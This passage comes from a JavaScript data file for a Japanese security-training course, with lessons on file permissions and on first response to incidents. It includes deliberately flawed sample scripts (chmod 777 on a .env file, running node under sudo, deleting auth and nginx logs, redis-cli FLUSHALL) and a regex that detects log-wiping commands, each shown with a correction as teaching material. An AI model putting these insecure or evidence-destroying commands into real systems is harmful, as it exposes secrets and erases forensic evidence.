          code: "- chmod 777 / 666 を使わない。秘密のファイルは 600、共有でも 640 まで。\n- アプリは専用の一般ユーザーで実行する（root で実行しない）。\n- ログにパスワード・トークン・個人情報を出さない。ログは構造化し、時刻は UTC にする。",
        },
      },
    },
    stickies: {
      filename: "deploy/setup.sh",
      code: `#!/bin/bash
set -e

cp .env /srv/app/.env
chmod 777 /srv/app/.env

mkdir -p /srv/app/logs
chmod -R 777 /srv/app

# アプリを起動
sudo node /srv/app/server.js`,
      stickies: [
        { line: 1, color: "blue", title: "このファイルの役割", body: "本番サーバーへ配置するスクリプトです。ここで付けた権限が、そのまま、本番の権限になります。" },
        { line: 5, color: "yellow", title: "chmod 777 .env", body: "全員が、読み書きできる状態です。秘密を読まれるだけでなく、書き換えられる恐れもあります。600 にします。" },
        { line: 8, color: "yellow", title: "chmod -R 777", body: "ディレクトリ全体を、全員に開放しています。必要な場所に、必要な権限だけを付けます。" },
        { line: 11, color: "green", title: "実務メモ：sudo で起動しない", body: "root 権限で動くと、1 つの脆弱性が、サーバー全体の乗っ取りになります。専用ユーザーで動かします。" },
      ],
    },
    bridge: {
      title: "権限とログの扱いを、コードレビューで見抜こう",
      note: "運用スクリプトや、ログ出力の PR にも、事故の種は混ざります。",
      actions: [
        { label: "🔍 PR コード監査 #066（認証のトラブルシュート用ログ）に挑戦", action: { kind: "audit", id: "066" } },
        { label: "🔍 PR コード監査 #103（管理画面の秘密情報）に挑戦", action: { kind: "audit", id: "103" } },
        { label: "🚨 インシデント調査：ログから、侵入の経路を追う", action: { kind: "incident" } },
      ],
    },
  },

  /* ============================== 卒業総合演習（s30） ============================== */
  s30: {
    id: "s30",
    hook: {
      id: "s30-hook",
      title: "初動でログを消して「きれいに」したら、何が起きたのか分からなくなった",
      intro:
        "不正ログインの疑いが出て、担当者は、あわててサーバーのログを消し、全員のパスワードを変えました。この初動は、あとの調査に、どう響くでしょうか？ 擬似デモで確かめます（実際の削除はしません）。",
      inputLabel: "初動のコマンド（編集できます）",
      initial: "cp -a /var/log/auth.log /evidence/ && sha256sum /evidence/auth.log",
      chips: [
        { label: "正規：証拠を保全してから調査", value: "cp -a /var/log/auth.log /evidence/ && sha256sum /evidence/auth.log" },
        { label: "事故：ログを消して仕切り直す", value: "rm -f /var/log/auth.log && systemctl restart sshd" },
      ],
      request: (v) => `# 担当者が最初に実行したコマンド\n$ ${v}\n\n# 翌日、経営から質問\n「いつ・どこから・何を持ち出されたのか？」`,
      simulate: (v) => {
        if (/\brm\b|truncate|>\s*\/var\/log|shred|history\s*-c/.test(v)) {
          return {
            breached: true,
            log: [
              "調査: /var/log/auth.log は存在しません",
              "分かること: なし（侵入の時刻・元の IP・使われたアカウントが特定できない）",
              "⚠ 被害の範囲を言えないため、全顧客へ通知せざるを得ず、再発防止策も作れません。",
            ],
          };
        }
        return {
          breached: false,
          log: ["証拠: /evidence/auth.log（SHA-256: 3f2a…c9e1）", "分かること: 02:13 に 192.0.2.77 から tanaka で成功ログイン。その前に 11 回の失敗", "（時刻・IP・アカウントが分かり、被害範囲を説明できます）"],
        };
      },
      think: {
        question: "初動として、いちばん大事なことは？",
        options: [
          "証拠（ログ）を、変更せずに保全してから、封じ込めと調査を進める",
          "とにかく早く、ログを消して、状況をきれいにする",
          "原因が分かるまで、誰にも報告しない",
        ],
        answer: 0,
        explain: "インシデント対応は、「検知 → 封じ込め → 根絶 → 復旧 → 事後レビュー」の順です。証拠を失うと、原因も、被害範囲も、再発防止も、分からなくなります（NIST SP 800-61）。",
      },
      essence: [
        "調査・修正・報告は、ひと続きの作業です。調査で原因を特定し、修正（PR）で塞ぎ、報告書で、再発防止まで書いて、はじめて完了です。",
        "証拠は、コピーして、ハッシュ値を記録し、元は触らない（保全）。時刻は、UTC か、タイムゾーンを明記します。",
        "最終報告書は、事実（ログの根拠）・影響範囲・原因・対策・再発防止の順に、根拠つきで書きます。推測は、推測と明記します。",
      ],
      fix: {
        beforeLabel: "Before（消して仕切り直し）",
        before: "rm -f /var/log/auth.log\nsystemctl restart sshd",
        afterLabel: "After（保全 → 封じ込め → 調査）",
        after: "cp -a /var/log/auth.log /evidence/ && sha256sum /evidence/auth.log > /evidence/auth.log.sha256\n# 封じ込め：該当セッションの失効・パスワードの強制リセット\n# 調査：コピーしたログで、タイムラインを作る",
        note: "元のログが残り、コピーのハッシュ値が記録されていること、タイムラインが説明できることを確かめます。",
      },
    },
    lens: {
      title: "調査 → 修正 → 報告を、3 つの深さで",
      simple: {
        paragraphs: [
          "たとえ：事故現場の保存です。現場を片づけてから警察を呼ぶと、原因が分からなくなります。写真を撮って、手を触れずに、調べます。",
          "1 行で：まず証拠を守る。それから、止めて、調べて、直して、報告する。",
        ],
      },
      tech: {
        paragraphs: [
          "NIST SP 800-61 の流れ（準備 → 検知と分析 → 封じ込め・根絶・復旧 → 事後活動）に沿って進めます。ログ・PCAP・監査ログを時系列に並べ、IoC（IP・ファイルのハッシュ・アカウント）を抽出します。",
          "修正は、原因に対する直接の修正（コード）と、再発防止（テスト・監視・規約）の 2 層で出します。",
        ],
      },
      ops: {
        paragraphs: [
          "最終報告書（CSIRT 向け）は、経営向けの要約と、技術者向けの詳細に分けます。根拠のログ行を、必ず添えます。",
          "AI アシスタント向けの規約には、次のように書いておきます。",
        ],
        code: {
          label: ".cursor/rules / CLAUDE.md に書く規約の例",
          code: "- インシデント対応では、ログの削除・上書きをしない。調査はコピーに対して行い、ハッシュ値を記録する。\n- 修正 PR には、原因・影響範囲・再発防止策（テスト・監視）を書く。\n- 報告書は、事実・推測・対策を分け、根拠のログ行を添える。",
        },
      },
    },
    stickies: {
      filename: "runbooks/first-response.sh",
      code: `#!/bin/bash
# 不正ログインの疑いが出たときの初動

echo "ログを整理します"
rm -f /var/log/auth.log
rm -f /var/log/nginx/access.log

# 全員のセッションを切る
redis-cli FLUSHALL

echo "完了。報告は落ち着いてから"`,
      stickies: [
        { line: 2, color: "blue", title: "このファイルの役割", body: "インシデントの初動をまとめた手順書です。慌てているときほど、書いてあるとおりに動かれます。" },
        { line: 5, color: "yellow", title: "ログの削除", body: "原因と被害範囲を調べる、唯一の手がかりを消しています。コピーして保全する手順に替えます。" },
        { line: 9, color: "yellow", title: "FLUSHALL", body: "セッション以外の、キャッシュやキューまで、すべて消えます。影響の範囲を、限定して失効させます。" },
        { line: 11, color: "green", title: "実務メモ：報告は、すぐに", body: "「落ち着いてから」では遅れます。検知した時刻から、連絡の期限（72 時間など）を、手順書に書いておきます。" },
      ],
    },
    bridge: {
      title: "総合演習の前に、調査と修正の勘所を確認しよう",
      note: "卒業総合演習は、インシデント調査 → 修正 PR → 最終報告書の、ひと続きです。",
      actions: [
        { label: "🚨 インシデント調査（Case 01〜03）に挑戦", action: { kind: "incident" } },
        { label: "🔍 PR コード監査 #107（AI エージェントの権限）に挑戦", action: { kind: "audit", id: "107" } },
        { label: "🔍 PR コード監査 #104（CI での信頼できないコード）に挑戦", action: { kind: "audit", id: "104" } },
      ],
    },
  },
};
